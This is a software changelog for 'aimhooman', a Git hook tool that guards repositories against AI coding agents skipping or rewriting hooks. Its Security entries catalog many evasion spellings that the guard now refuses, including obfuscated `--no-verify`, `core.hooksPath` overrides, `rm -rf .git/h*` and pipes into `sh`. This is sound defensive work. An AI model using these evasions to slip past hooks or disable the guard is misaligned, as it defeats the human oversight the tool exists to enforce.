- Standalone commands and Git aliases or scripts that delete, overwrite, or redirect `.git/hooks`, `.git/config`, or global Git config (including `git config core.hooksPath`, `git config --edit`, and protected section removals) are refused by `PreToolUse` on every profile.
- Strict-profile pipeline filtering no longer treats inline runtime eval flags, stdin execution, delegation wrappers (`npx`, `npm exec`, `pnpm`, `yarn`, `bun`, `uv run`, `bundle exec`, Python `cProfile`/`profile`/`trace`/`pdb`/`runpy`), or code-executing runtime environment variables as benign sources.
- Agent-side guards now inspect PowerShell and `cmd` spellings (backtick and caret escapes, `-EncodedCommand`), additional `bun`/`php`/`ruby`/`perl`/`awk`/`make` eval forms, and chained hook self-truncation.
- Policy-file write checks now cover shell redirects, `sed` and interpreter writers, copy and archive targets, Windows 8.3 tilde paths, and `cd` chains.
- `action.yml` now runs the bundled zero-dependency CLI by default instead of installing `@latest` from npm, and explicit `version` installs pass `--ignore-scripts`.

### Added

- Added `attribution.cursor-coauthor`, Gemini support in `attribution.generated-with` and the `commit-msg` anchor pattern, `cursoragent@cursor.com` in `attribution.ai-noreply`, `gemini` and `cursor` in `marker.ai-authored`, and root case-folding for `.github/copilot-instructions.md`.

### Fixed

- Pure-deletion diffs no longer trigger a whole-blob content scan of untouched lines, oversized binary probing batches objects within a 16 MiB cap, and non-blob `cat-file --batch` records advance framing cleanly.
- `commitmsg` now enforces the strict floor on unreadable message files and clean-marker deduplication, checks hook integrity before skipping unreadable messages, validates `--tree` before scanning, and avoids building the temporary tree index twice.
- Chained compiled binary hooks without a `#!` line execute directly instead of being sourced by `/bin/sh`.
- `status` reports the clone-local strict floor with the right `init --profile` remediation, `doctor` verifies the managed `.gitignore` block when `init --gitignore` is enabled, and local rule packs with a leading UTF-8 BOM load cleanly.
- `warnIncompleteOnce` and ignored-artifact notices create the state directory when missing, `refused-commits` deduplicates entries, `commitTree` uses the sanitized Git environment without leaking stderr, and unexpected `TypeError`s exit 30 instead of 20.

## [0.7.1] - 2026-11-09

### Security

- A `#` comment is cut before the line is read, so an apostrophe in `# don't hurry` no longer hides the command on the next line from the agent guard.
- The agent guard reads Git inside `( )` and `{ }` groups, `$( )` and `<( )` substitutions, and after programs that run another, such as `caffeinate`, `arch` or `xcrun`.
- Git that skips or repoints the hooks is refused inside `python -c`, `node -e`, `perl -e`, `ruby -e`, `awk` and `make --eval` code.
- A makefile, `package.json` script or shell script that a command runs is read, and refused when its Git skips or repoints the hooks.
- A script written with `echo`, `printf` or `tee` and run in the same line, as in `echo '...' > r.sh && sh r.sh`, is read before it runs.
- A process substitution that feeds a shell, as in `tee >(sh)` and `bash <(...)`, is refused beside a Git command.
- A quote left open in a heredoc body, as in `echo it's`, no longer hides the commands after the terminator from the agent guard.
- A quote, `#` comment or line break inside a `$( )` or backtick substitution no longer hides the commands after it from the agent guard, as in `echo "$(echo "it's")" ; git push --no-verify origin wip`. Text the guard cannot follow there (a `case` statement, a multi-line `$(( ))`, a quoted `${x:-"..."}`) is refused.
- zsh code behind `=( )`, a glob qualifier such as `*(e:cmd:)` and the `e` flag of `${(e)x}` is read or refused, so it can no longer carry a push that skips the hooks past the agent guard.
- A harmless Git command such as `git add` beside a pipe into a shell no longer lets that pipe through.
- `-c hook.<name>.command`, `-c protocol.ext.allow` and `-c protocol.allow` are refused for every Git command, and a stored config hook stops Git commands until it is removed.
- Hook and config paths count however they are spelled: `.git//hooks`, `.git/./hooks`, `.git/[h]ooks`, the `.git` directory, a global gitconfig, or a path after `cd .git`.
- An agent can no longer run `aimhooman allow`, `review`, `policy-review`, `uninstall`, `override remove` or `reset`, or `init` to a profile other than strict or the current one, nor change files in `.git/aimhooman`.
- Those aimhooman commands, and a script written in the same line, are read behind `find -exec`, `xargs`, `su -c`, `watch`, `parallel` and in `python -c`, `node -e`, `perl -e`, `ruby -e` and `make --eval` code; a subcommand in a variable, as in `aimhooman $SUB`, is refused.
- `core.bare = true` in `.git/config` no longer switches off the final ref guard and `pre-push` in a repository that has a worktree; only a repository whose control directory is not named `.git` is taken for bare.
- On `strict`, a hook whose aimhooman CLI file is missing stops the operation instead of warning and going on; `clean` and `compliance` still warn.
- An agent can no longer stage or commit `.aimhooman.json`, and a clone that chose `strict` keeps it against a policy file a commit made there adds; the commit is judged by the policy in its own tree, so adding the file used to lower the profile it was judged by.
- The final ref guard reads the message of every commit made in the clone, whatever moves the branch: several commits in one update, a branch made at a commit, a forced move, `reset --hard` and a fast-forward over commits made with the hooks off were skipped. History a fetch brought in is still not read, but a fetch from the repository itself and an address given to the update do not make a commit someone else's.

### Fixed

- A pull of one commit that the same user made on another machine, adding a policy weaker than the strict profile the clone chose, is no longer refused; a commit a fetch brought in rules whoever committed it.
- The agent guard no longer refuses a command for an output redirect alone; a redirect into the hooks or `.git/config` still is.
- A nested shell read in full, as in `bash -c 'npm test'`, is judged by what it runs.
- A word holding a value in a push, as in `git push origin "$BRANCH"`, passes except on strict; a line that spells `--no-verify` stays refused.
- A pager in a stored Git setting or in `GIT_PAGER` is no longer read as a pipeline.
- Listings with an expanded pattern, `arr[0]=x`, `$GIT status` and `./$SCRIPT` are no longer refused.
- A substitution that only supplies text to `gh`, `ls`, `cat`, `grep`, `kill`, `docker`, `cd` and the like, as in `gh pr create --body "$(cat <<'EOF' ...)"`, no longer makes the line refused on any profile.
- Git behind `find -execdir`, `parallel` or `submodule foreach` is refused only when it skips the hooks.
- A plain editor, as in `GIT_EDITOR=true git rebase --continue` or `-c core.editor=true`, is no longer refused as a skipped hook, in a line or in a script; an editor that is a path, a script or a command that pushes still is.
- A comment that names `git push --no-verify`, and a `{ }` group of read-only Git commands, are no longer refused.
- Long chains of `env`, `nice`, `sudo` or assignments are decided quickly, and very large commands no longer crash the parser.
- A commit the final ref guard refused stays refused under another committer identity, and no branch can be started on it.
- With `log.showSignature` set, a signed commit made here is no longer read as someone else's.
- An empty or broken ref file no longer makes the final ref guard refuse an update.
- An AI co-author or generated-with line is matched in the forms Git reads as a trailer: white space before the colon, text after the address, folded over two lines, and a generated-with line as a bullet, a quote, in italics or with a link.
- Advisory reviews are named for `git am` and for a message changed with `--amend --no-verify`, and no longer for a commit a fetch brought in.
- `aimhooman init` after `pre-commit install` keeps both hooks running instead of failing.
- A commit that adds `.aimhooman.json` as a directory or a submodule no longer makes every pull, reset and checkout that carries it fail at `clean`; it is read like a symlink there.
- `git symbolic-ref refs/heads/<name> <ref>` and its deletion are no longer stopped as a malformed reference update.
- A hook that mentions pre-commit's header is no longer taken for its script, and a removed `.legacy` hook no longer fails every commit once `aimhooman init` rewrites the shim.
- A branch pushed under another name (`git push origin wip:other`, `HEAD:other`, `wip~0:other`) is scanned like the branch itself.
- A plain `aimhooman init` keeps the profile the clone already uses instead of resetting it to `clean`, and asks for `--profile` when it cannot read it.

## [0.7.0] - 2026-11-08

### Security

- The agent guard reads the commands Git runs for `rebase --exec`,
  `submodule foreach` and `bisect run`, and refuses a commit, push or other
  guarded Git command inside them.
- The agent guard refuses a Git alias whose expansion makes Git run a command,
  such as `rebase --exec` or `submodule foreach`.
- The agent guard reads the commands Git runs for `difftool -x`,
  `--upload-pack`, `archive --exec` and `grep -O`, and refuses a guarded Git
  command inside them.
- The agent guard reads command-valued config (`-c diff.external`,
  `core.sshCommand`, `core.fsmonitor`, `credential.helper` and the like),
  variables such as `GIT_EXTERNAL_DIFF` and `GIT_SSH_COMMAND`, `ext::` URLs and
  values stored with `git config` the same way.
- The agent guard reads a credential helper written as a shell function
  (`!f() { ...; }; f`) through the commands in its body, so a helper that
  pushes is refused and one that prints a token is not.
- The agent guard refuses a line that can run Git while a config file, an
  included one too, sets a command that commits, moves refs or changes the
  hooks path, such as a `core.pager` that runs `git commit --no-verify`.
  `git config` stays allowed, to fix the setting.
- The agent guard refuses a commit after a command that names `.git/config`,
  which can repoint the hooks.
- The agent guard refuses a commit after `echo` or `printf` writes into the
  hooks directory, or after a `sh -c` command that touches the hooks.
- The agent guard refuses a hooks-path override however the shell spells it
  (`$'...'`, `{a..b}`, `$VAR`, a PowerShell backtick), after a Git option it does
  not know, behind `time` or `timeout`, or through a dashed program such as
  `git-commit`.
- On `strict`, the agent guard refuses `--no-verify` written as a word the shell
  expands, such as `$'--no-verify'` or `{--no-verify,}`.
- The agent guard refuses `git push --no-verify`, which skips pre-push, on
  every profile, and refuses any push while pre-push is not installed.
- On `strict`, the agent guard refuses `git merge --no-verify` and
  `git pull --no-verify`.
- The agent guard reads Git commands behind `time`, `timeout`, `nice` and
  similar prefixes, and the push, merge and pull options an alias passes on, so
  `time git push --no-verify` and an alias for `push` with `--no-verify` are
  refused.
- The agent guard refuses `git push --rece=` and `--ex=`, which Git takes as
  `--receive-pack` and `--exec`.
- The agent guard reads a `$'...'` string the way the shell does: an escaped
  quote (`$'\''`) no longer hides the command after it, and an escape that
  spells a character (`$'\x67it'`) is decoded.
- The agent guard reads the command in a `case` branch, so
  `case x in x) git push --no-verify origin main;; esac` is refused like the
  command on its own.
- The release workflow verifies with read-only permissions and publishes the
  tarball it verified, only for a tag on `main` that names the `package.json`
  version.
- The final ref guard reads the message of an initial commit, an orphan root
  and a merge made here, so `--no-verify` no longer carries an AI trailer past
  it; fetched history stays exempt.
- The final ref guard scans a commit made while HEAD names a ref outside
  `refs/heads`. Run `aimhooman init` to update installed hooks.
- The agent guard refuses a command word the shell can expand into Git:
  `git${IFS}push`, `/usr/bin/gi? push`, `{git,push}`, zsh's `=git`, a variable
  the same line sets to anything but a plain value, a positional parameter, or
  `$G` before arguments that skip the hooks, such as `push --no-verify`. A
  plain value is read as the command it names.
- A glob that can match a file named like an option, such as `--no-ver*` or
  `-*`, counts as a possible `--no-verify`.
- The agent guard refuses a line where `printf -v` sets a variable Git runs or
  reads config from, such as `GIT_SSH_COMMAND`, or an array element, whose
  subscript zsh evaluates.
- The agent guard reads the Git command behind `sudo` and `doas`, with an
  uncertain target, and a push or merge behind `su -c`, `xargs`, `find -exec`
  and other wrappers, including an `sh -c` they run, so
  `sudo git push --no-verify` is refused.
- Long command lines are decided in time proportional to their length, and
  each repository is read once per line; 12 KB of `sh -c` took 10 s and 500
  chained Git commands 4.8 s, past Copilot's 5-second hook timeout.

### Fixed

- On `compliance`, a review-required finding no longer aborts the commit or
  push at the final guards; it stays a notice, as on `clean`.
- Commit and range scans check a renamed file in full under its new path, so
  content moved out of an excepted path is no longer skipped.
- A `diff.interHunkContext` setting no longer hides later hunks from commit and
  range scans.
- `GIT_DIFF_OPTS`, a textconv filter or an external diff no longer change the
  diff that commit and range scans read.
- Old content in a file whose path holds a space is no longer reported again by
  commit and range scans.
- A UTF-16 file over the size limit is skipped for size, leaving the scan
  incomplete, instead of being counted as binary.
- Commit and range scans read UTF-16 files whole, so a marker on a changed line
  is no longer missed where Git's line numbers do not match the text.
- The commit-msg hook ignores what Git cuts at the scissors line of an edited
  message, the diff `git commit -v` adds or text under `commit.cleanup=scissors`,
  honoring `core.commentChar` and `core.commentString`.
- pre-push accepts a local ref with spaces, such as `main@{1 minute ago}`, and
  scans a push whose local ref holds two spaces in a row; run `aimhooman init`
  to update installed hooks.
- `status` reports the strict profile HEAD's policy keeps over a weaker staged
  one, and `check -m` reads the staged policy as the commit hooks do.
- Incomplete-scan warnings escape control characters in skipped paths.
- A committed `.aimhooman.json` this version cannot read no longer blocks the
  commit that repairs it, and `policy-review` can acknowledge it; a commit that
  carries it forward unchanged is scanned as strict instead of refused.
- Refreshing the managed exclude block keeps it in place, so a `!` negation
  written below it keeps working.
- Claude Code worktrees (`.claude/worktrees/`) and `CLAUDE.local.md` are kept
  out of commits.
- A chained hook written for bash, Python or Node, such as the one pre-commit.com
  installs, runs as a program; `/bin/sh` sourced it, which broke every commit on
  Debian and Ubuntu. Run `aimhooman init` to update installed hooks.
- A chained sh hook keeps the `-e` on its `#!` line, so `#!/bin/sh -e` stops at
  a failing command instead of letting the commit through.
- A clone, or a first pull from a configured remote, under global hooks no
  longer scans every commit ever made, or fails on residue in an old one: a
  branch created with no other local branch skips the commits a remote-tracking
  ref already holds, and checks its tip.
- Files inside Aider's `.aider.tags.cache.v*/` directories are caught; the old
  `.aider.*` pattern matched only the directory name.
- The pre-commit.com hook runs on every commit, including commits that only
  delete files or add symlinks; pre-commit skipped it when no file matched.
- A refused `init` no longer removes the dispatchers and chained hooks an
  earlier `init` installed.
- `init` refuses, instead of deleting it, when another tool's hook was written
  over the dispatcher after the original was chained.
- `init` refuses, instead of rewriting it, a dispatcher edited after install,
  such as one with a `git lfs` line appended.
- The GitHub Action scans a new branch from its merge base with the default
  branch, not from the root commit, and passes when the branch adds nothing.
- The GitHub Action scans from the root commit, instead of failing, when a
  force-push left the event's base unreachable.
- On Windows, taking a lock no longer fails with `EPERM` when another process
  deleted a lock file it still holds open.
- `check --profile` names where the repository's profile comes from when it
  refuses to swap `clean` and `compliance`.
- On `clean` and `compliance`, a review-required finding is printed for a
  commit made with `--no-verify` or by cherry-pick, once; a rebase or a push
  of it repeats nothing.
- `uninstall` removes a dispatcher that pre-commit.com moved aside as
  `.legacy`, giving that file back the hook it chained, instead of leaving it
  running.
- `git clone --depth 1` succeeds under global hooks: the final ref guard no
  longer stops on the shallow tip it has no parent to diff against.
- A pull that fast-forwards one commit someone else made no longer fails on
  that commit's message; a commit by this identity is still read.
- Branch switches, tags and the `preparing` phase of a ref update no longer
  start Node. Run `aimhooman init` to update installed hooks.
- `doctor` reports dispatchers left pointing at a moved or renamed repository;
  `init` re-pins them.
- `init --global` and `uninstall --global` read `core.hooksPath` as Git applies
  it (`~`, a trailing slash, an included file), so uninstall no longer removes
  dispatchers the setting still names.
- On `strict`, read-only pipelines such as `git log | head` and `npm test | tail`
  are allowed.
- `||` is no longer read as a pipe, so `git pull || echo failed` is allowed.
- `git branch` and `git tag` listings with `--sort=`, `--format`, `--merged`,
  `--contains`, `--points-at` or `-av`, plus `git remote get-url` and
  `git worktree list`, count as read-only.
- `echo {} > f.json` is no longer taken for a function definition.
- A command line that ends in `|` no longer makes the agent guard fail with an
  internal error.

### Changed

- `.aider.conf.yml` and other Aider project config are no longer blocked; the
  rule covers Aider's history and cache files only.
- SpecStory project config (`.specstory/cli/`, `.project.json`, `.gitignore`,
  `.what-is-this.md`) is no longer blocked; everything else under `.specstory/`
  is, and the managed exclude re-includes that config with `!` lines.
- A local rule whose exceptions stay inside its own directory joins the
  managed exclude block, with `!` lines for them.
- `.agent/` is no longer blocked or excluded: Google Antigravity still reads
  workspace rules and workflows from it.
- A chained bash hook sees the backup path as `$0`. `init` puts a shim beside
  the backup, so pre-commit.com still runs the `.legacy` hook it moved aside.
- The npm package no longer ships the logos or the Codex manifest validator,
  which only this repository uses.
- `docs/ai-artifacts.gitignore` drops root patterns that a `**/` twin already
  covers.

## [0.6.0] - 2026-08-12

### Security

- A source line beginning `++ ` forged a diff header. A unified diff renders an
  added line as `+` plus its content, so that line arrived at the hunk parser as
  `+++ ...`, the shape of a new-file header. Every later hunk of that file was
  filed under a path nothing scans, the rest of the file was never handed to the
  content rules, and the scan still reported complete coverage — so no
  incomplete reason was recorded and the fail-closed paths never engaged. It
  needed no `--no-verify`: a cherry-pick or a fetched commit reaches the same
  blind path, which is the layer `--no-verify` cannot skip. Hunk bodies now run
  against the line budget each `@@` header declares.
- The inline `--config-env=core.hooksPath=...` spelling set the bypass flag but
  never the hooks-path override flag, unlike the three sibling branches beside
  it, so a commit carrying it passed the agent guard and was handed an advisory
  naming `--no-verify`, which was not present. The class test claimed to assert
  the whole set and listed six forms; it lists ten now.
- `rm -rf .git/h*` read as an ordinary prefix, because the hooks-directory test
  matched the literal `.git/hooks`. It now matches the path segment, and covers
  `--git-path hooks`, while `cat .git/HEAD && git commit` stays allowed.
- Root instruction files matched case-sensitively while every sibling path rule
  folds case. On APFS and NTFS `claude.md` is the same file as `CLAUDE.md`, so
  the guarded spelling was one keystroke from being skipped. Paths deeper in the
  tree stay case-sensitive, where these names are ordinary documentation.
- UTF-16 text was classified as binary on its NUL padding and skipped whole. A
  byte-order mark says the bytes are text, so a marked blob is now decoded and
  scanned; PowerShell 5.1 writes exactly that from `>`, `Out-File` and
  `Tee-Object`. Unmarked NUL data still skips as binary.

### Fixed

- `init` chained anything it did not recognise, including one of its own
  dispatchers left damaged by a partial write. That backup then named itself as
  its own predecessor, so the hook would exec itself without bound. `init` also
  copied over an existing chained backup, so any tool that installed over the
  dispatcher destroyed the user's original hook on the next run. The stored
  backup is kept now, and a file already pointing at the backup slot is replaced
  rather than chained.
- `uninstall` restored a self-referencing backup as if it were the user's hook,
  and skipped `.git/hooks` entirely once `core.hooksPath` moved elsewhere. Those
  dispatchers were dormant, not gone: unset the setting and they guard again,
  while `uninstall` had already reported success. It clears the repository hooks
  directory as well as the configured one now.
- Automatic repair restores staged deletions it cannot rule out as the source of
  an undetectable rename. That sweep stays, but it never said so: a developer who
  staged `git rm --cached legacy.txt` alongside a blocked artifact got a clean
  `git status`, the file still tracked, and a commit message describing an
  untracking the commit did not carry. The repair names what it took and how to
  stage the removal again.
- The agent guard refused every Git command that followed another on one shell
  line. `git commit && git push`, `git fetch && git rebase`,
  `git remote -v && git push` and `git stash list && git commit` all denied, and
  lines with no commit in them were still told to run the commit separately.
  What decides it now is whether the earlier command moved something a later
  policy resolution reads. `symbolic-ref`, `update-ref`, `rm --cached` and
  `stash pop` still raise it; they move HEAD or the index unwatched.
- A `.aimhooman.json` this version cannot parse, anywhere in fetched history,
  made the final ref guard refuse every update that would introduce it — pull,
  merge, reset, and `--no-verify` alike, with no message pointing at a way out.
  Pulling the fix did not help either, because the revert's own scan threw on
  its parent's policy. History is not the receiving developer's to fix: the
  guard now scans under a profile local config can reach and reports which
  commit it could not read. The worktree, the index, and direct questions like
  `check --commit` keep the hard error.
- The refusal for a worktree hooks path promised Git would track a directory
  whose contents it already ignores, and the husky notes named `.husky` where
  husky 9 sets `.husky/_`. Both corrected, with the exclude route that lets
  `init` manage that directory added.

### Changed

- `unstagePaths` hands git the pathspec list in a file rather than down its
  stdin. Past the pipe buffer — 64 KiB, and 16 KiB to start with on macOS — the
  synchronous write has to interleave with git's reads, and a stall there is not
  a slow call: it runs the full 120-second timeout and then fails the repair.

## [0.5.1] - 2026-08-08

### Changed

- Releases now authenticate through npm trusted publishing. The job exchanges
  its GitHub OIDC identity for a short-lived credential at publish time, so the
  repository no longer holds an npm token: nothing to leak, expire, or rotate.
  npm revoked classic tokens in December 2025 and puts a 90-day clock on the
  granular tokens that replaced them, so a credential-free path is the only one
  that does not need renewing on a timer.
- `CONTRIBUTING.md` documents that path in place of the token setup it used to
  describe, and records that the registered publisher pins the `release.yml`
  filename — renaming that file stops releases until the publisher is updated.

### Fixed

- The GitHub Action example in `docs/integrations.md` pinned `@v0.3.0`, three
  minors behind, so a reader copying it wired up an old action from a page that
  read as current. The release gate added in 0.5.0 only guarded the
  pre-commit.com `rev:`, which is how this one drifted unnoticed; it now checks
  every pin on the page, including the versions quoted in the prose around them.

Nothing else changed: this release carries no code, rule, or behaviour change,
and its packaged contents differ from 0.5.0 only in that documentation. It
exists to exercise the new publishing path while the previous token is still
valid as a fallback.

## [0.5.0] - 2026-08-08

### Added

- New catalog rule `aimhooman.lock-residue` blocks aimhooman's own state-lock
  files and queue candidates (`*.aimhooman.lock`, `*.aimhooman.lock.queue/**`).
  A contender killed mid-write leaves a candidate JSON behind, and beside a
  worktree `.gitignore` that file sat where the next `git add .` would take it.

### Fixed

- `pre-push` no longer stops a legitimate push with exit 30 when the remote
  object ID in the hook input does not exist locally — the force-push-over-a-
  moved-remote case githooks(5) documents. Git cannot subtract an absent
  commit, so the scan now measures the pushed history against the gated branch
  tips instead, a superset that never skips a commit; any other resolution
  failure still stops the push.
- The final ref guard no longer vetoes read-only navigation. Detaching HEAD
  writes it as a direct ref for the first time, so the old value arrives as
  zeros; that transition only points at a commit that already exists, and
  scanning it as a branch creation blocked `git fetch && git checkout
  FETCH_HEAD` whenever the fetched history carried residue — with remediation
  advice that did not apply. A commit made while detached still arrives with
  the previous position as its old value and is still scanned.
- The PreToolUse advisory path no longer emits a permission decision. An
  `allow` auto-approves the command and skips the host's own permission rules
  — precisely when findings exist. Advisories now ride along as context only,
  mirroring the deliberate silence of the no-findings path.
- `aimhooman init` now names the cause when it declines over a symlinked or
  foreign hook. The warning was only carried into the failure message for a
  shared hooks path, so every other refusal read as a bare "hook installation
  incomplete".
- State-lock queues no longer outlive their lock. Every release now sweeps its
  emptied queue directory — for a clone that opted into `--gitignore`, that
  directory sat permanently in the worktree of the very tool that removes
  residue. An uninstall on a hooks directory that refuses the lock's first
  write now reports the dispatchers as still in place instead of dying on a
  bare `mkdir` error.
- The reference-transaction fast path pins `PATH` before calling `dirname`,
  matching the commit-msg filter: on a GUI client with a minimal `PATH`, a
  tag, fetch, or stash could fail with a misleading "guards changed" message.
- The lock queue's tiebreak compares tokens by code unit instead of
  `localeCompare`, so two contenders running under different locales can no
  longer order the same pair of tokens differently.
- The incomplete-scan warning path in `precommit` tolerates a `write-tree`
  that cannot answer; the dedup key degrades to an undeduplicated warning
  instead of converting a warn-and-continue into a stopped commit.

### Changed

- The shell static-analysis layer moved out of `src/hook.mjs` (3,257 lines)
  into `src/shell-parse.mjs`; the hook adapter keeps only the decision
  cascade. The guard-command engine (repair loop, marker dedup, introduced-
  commit resolution) moved from `bin/aimhooman.mjs` into `src/guard.mjs`, and
  the report renderers it shares moved into `src/report.mjs`. `git diff --raw`
  parsing, the plumbing spawn wrapper, and `typeForMode` are now shared
  between `gitx` and `history-scan` instead of duplicated.
- `resolvePolicy` accepts exactly one canonical option shape
  (`{ target, revision?, profile?, strictFloor? }`); the alternate spellings
  were dead flexibility.
- Coverage gates ratcheted from lines 75 / branches 60 / functions 85 to
  85 / 75 / 90, a few points under the measured tree so a large regression can
  no longer ride under thresholds set for an older, smaller suite.
- `npm run check:static` skips the actionlint workflow lint with a loud
  warning when no Go toolchain is on `PATH` outside CI, so `npm run verify`
  stays runnable for contributors without Go; CI still enforces it.
- `scripts/validate.mjs` now fails when the pre-commit.com example in
  `docs/integrations.md` pins a tag other than the released version — the
  example had drifted two minors behind, installing a guard without the
  raw-object-ID push closure.
- `docs/faq.md` now quantifies the commit overhead the field tests measured
  (median ~0.7–0.9 s per ordinary commit) instead of answering qualitatively.

## [0.4.1] - 2026-07-22

### Fixed

- Every commit and every push could be blocked on Windows after
  `init --global`. Git canonicalises a path through the OS, lengthening 8.3
  short names and correcting case, while Node's `realpathSync` only follows
  symlinks and echoes back the spelling it was handed. The hooks directory Git
  reported and the one built from the home directory were then two spellings of
  one directory that failed to compare equal, every managed dispatcher read as
  belonging to another repository, and the guard-integrity check stopped the
  operation. The remedy it printed — rerun `init` — re-baked the same spelling
  and could not help. Paths now canonicalise through the same OS call Git makes.
- A repository entered through a symlinked path saw every managed hook as
  foreign when `core.hooksPath` pointed outside `.git`. Only `--git-common-dir`
  comes back relative, and only from a subdirectory, and it was resolved
  against the caller's spelling of the working directory rather than the
  physical one. A hooks path inside `.git` was never affected.
- A dispatcher no longer fails to recognise itself when the repository path
  contains a newline or carriage return. The ownership check read the baked
  chained path back with a regex that stops at both characters, so `init`
  reported the installation as incomplete and rolled back.
- A failed `init --global` now rolls back every dispatcher it wrote. The
  rollback snapshotted the four hooks the guard requires to be active instead
  of the five an install writes, so a global init that landed the hooks and
  then failed to write `core.hooksPath` left `pre-push` behind in a directory
  `core.hooksPath` never came to point at.

## [0.4.0] - 2026-07-20

### Added

- New managed `pre-push` hook (`pushcheck`) that scans every commit a push
  would introduce, messages included. A commit vetoed by the
  reference-transaction guard stays in the local object store, and pushing that
  raw object ID (`git push <remote> <sha>:<ref>`) moved no local branch, so it
  sailed past every guard; the veto message even printed the SHA. Such pushes
  are now rejected before any objects are sent. Deletions carry nothing and
  pass without scanning.

### Changed

- A scan whose only gap is a file over the per-file size budget no longer
  wedges commits on `clean`/`compliance`: the final ref guard warns and
  continues instead of vetoing, because path rules still covered the file.
  `strict` stays fail-closed (exit 31) on any incomplete scan, and every other
  gap (total byte budget, unreadable objects, rule-pack errors) stays
  fail-closed on all profiles.
- Commit overhead: the `commit-msg` dispatcher greps the message for the
  attribution-rule anchors and skips its Node spawn when none is present (a
  local rule pack or a missing `pre-commit` dispatcher re-enables the spawn,
  since the "tree already scanned" premise needs both), and `pre-commit` skips
  its spawn when the index is empty. A typical commit goes from three Node
  spawns to two; an empty commit to one.
- The `not very hooman.` banner now appears only when a finding actually stops
  or reshapes the operation (a block). A pure review advisory, where the
  commit proceeds untouched, prints without it so the banner keeps its meaning.
- A blocked strict-policy downgrade or deletion now prints the exact
  `aimhooman policy-review` invocation — oids included — instead of pointing at
  "the reviewed migration command"; running the printed command unlocks the
  commit.
- A non-blocking "scan incomplete" warning (the oversized-file case) prints
  once per tree and gap instead of once per hook: pre-commit, commit-msg, the
  final ref guard, and pre-push share a notice marker, so the same oversized
  file no longer warns three times in one commit.

## [0.3.1] - 2026-07-19

### Fixed

- `fix` on a strict policy no longer exits 11 (review required) when the
  message holds a removable attribution line but the recheck of the cleaned
  message stays incomplete; it exits 31, the same verdict `--apply` reaches
  for the same content.
- `commitmsg` printed the blocking "scan incomplete … and retry" framing for
  a tree scan that stopped at exit 11 on the compliance profile; the framing
  now follows the profile, matching `check` and `fix`.
- `loadOverrides` burned the full lock retry budget (~50 × 10 ms) when a
  caller already held `overrides.json.lock` (every `allow`/`deny`/`override`/
  `review`/`policy-review` write); the warn-once migration persist now takes
  one lock attempt and skips quietly when the lock is held.
- Two-arg `loadConfig(stateDir, root)` dropped the per-clone `gitignore`
  record whenever a project policy owned the profile; the record is now read
  best effort from config.json.
- Session-start hook: a failed `.git/info/exclude` refresh no longer skips
  the worktree `.gitignore` refresh; each has its own silent failure, like
  the pre-tool-use path.
- `uninstall` now also sweeps the worktree `.gitignore` lock queue left by
  `init --gitignore`; the sweep previously covered only the three `.git`-side
  queues.
- `action.yml` gained a `version` input (default `latest`) so the installed
  CLI can be pinned (pinning the action tag never pinned the CLI), and its
  `actions/setup-node` step is pinned to the same SHA the test workflow uses.
- The tarball now ships `docs/secrets.md`, `docs/policy.md`,
  `docs/cli-reference.md`, `docs/faq.md`, and `docs/integrations.md`; links
  to them from the README and the catalog dangled inside node_modules.
- Documentation and comment accuracy: the Cursor manifest description and the
  usage and integrations exit-code lines no longer mention secret scanning
  and now name the strict/final-guard scope of exit 31; the README flowchart
  no longer implies an incomplete scan blocks pre-commit on every profile;
  `docs/policy.md` states correctly that strict turns policy-file and
  agent-instruction findings into blocks and that only the policy
  downgrade/removal block is allow-proof; the 0.3.0 binary bullet, the FAQ
  budget answer, and two stale comments now describe what the code does.

### Removed

- Dead code: the unreachable `release` branch of
  `scripts/scan-ci-history.mjs` (no workflow sets that context) along with
  `selectReleaseBase` and the `RELEASE_ENVIRONMENT_VERIFIED` contract; the
  never-produced `object-read-failed` incomplete reason; the callerless
  `repeatable` option in the argument parser; and eight unused `node:fs`
  imports in `src/gitx.mjs`.

## [0.3.0] - 2026-07-19

This release narrows aimhooman to the job it does better than anyone else:
keeping AI tooling residue and attribution out of Git history. Secret
scanning leaves the product — dedicated tools do it better, and
`docs/secrets.md` shows the gitleaks setup that replaces it. Commits also
get less brittle: a scan that cannot cover everything now warns on the
frictionless profiles instead of stopping the first hook, while the final
reference-transaction guard keeps its veto on every profile.

### Removed

- **Breaking: built-in secret scanning is gone.** `rules/secrets.json` and
  the four secret path rules (`secret.dotenv`, `secret.private-key`,
  `secret.aws-credentials`, `secret.claude-credentials`) no longer ship, so
  `.env` files, private keys, and provider tokens are not detected by
  aimhooman anymore. Pair it with gitleaks — `docs/secrets.md` has the
  pre-commit and GitHub Actions setup. The agent-facing instruction files
  still tell agents not to commit secrets; only the mechanical scanner
  moved out.
- `init --grandfather-secrets` and the `--scope secret-path` override are
  gone with the scanner. Legacy `secret-path` entries in an existing
  `overrides.json` are dropped on load with a warning naming the file.
  A secret already in history needs rotation and a gitleaks run, not
  aimhooman.
- In-budget binary blobs are no longer content-scanned: v0.2.0 read their
  bytes for secrets, and with the scanner gone they now skip as binary. The
  oversized-file probe is unchanged — binary up to 16 MiB still skips
  complete, and binary over it is still a size-limit skip that leaves the
  scan incomplete.

### Added

- `aimhooman init --gitignore`: opt-in that also writes the managed
  AI-artifact pattern block into the worktree `.gitignore`, so a team can
  commit it and share the ignore set across clones. The default stays
  local (`.git/info/exclude`); `status` shows the block and `uninstall`
  removes it. Gitignore matching is case-sensitive.
- `docs/ai-artifacts.gitignore` and `docs/catalog.md`: the detection
  catalog as a standalone resource, generated from `rules/*.json` by
  `npm run sync:catalog` and kept honest in CI. Just want the ignore
  list? Copy the first file.
- `.pre-commit-hooks.yaml`: run aimhooman from the pre-commit.com
  framework (`aimhooman check --staged`).
- `action.yml`: a composite GitHub Action that runs
  `aimhooman check --range <base>...<head>` in CI. See
  `docs/integrations.md` for it, the pre-commit.com config, and honest
  husky/lint-staged notes.
- Docs gained `docs/policy.md`, `docs/cli-reference.md`, `docs/faq.md`,
  `docs/integrations.md`, and `docs/secrets.md`.

### Changed

- An incomplete scan (an oversized file, a budget hit, an unloadable
  local rule pack) now warns and continues on `clean`/`compliance` in
  `check`, `fix`, `pre-commit`, and `commit-msg` instead of stopping at
  exit 31. `strict` stays fail-closed, and so does the
  reference-transaction guard on every profile — the stop moved from the
  first hook to the final ref boundary, which `--no-verify` cannot skip.
- The README slimmed from 481 to 162 lines. The detail it carried —
  versioned team policy, overrides, command and exit-code references,
  the FAQ — moved into `docs/` unchanged in substance.

## [0.2.0] - 2026-07-19

This release works through the findings of the cross-ecosystem field test
(8 upstream clones, 6 language loops, a local bare remote, and a private
GitHub sandbox). The headline: `allow` no longer says yes when it means no —
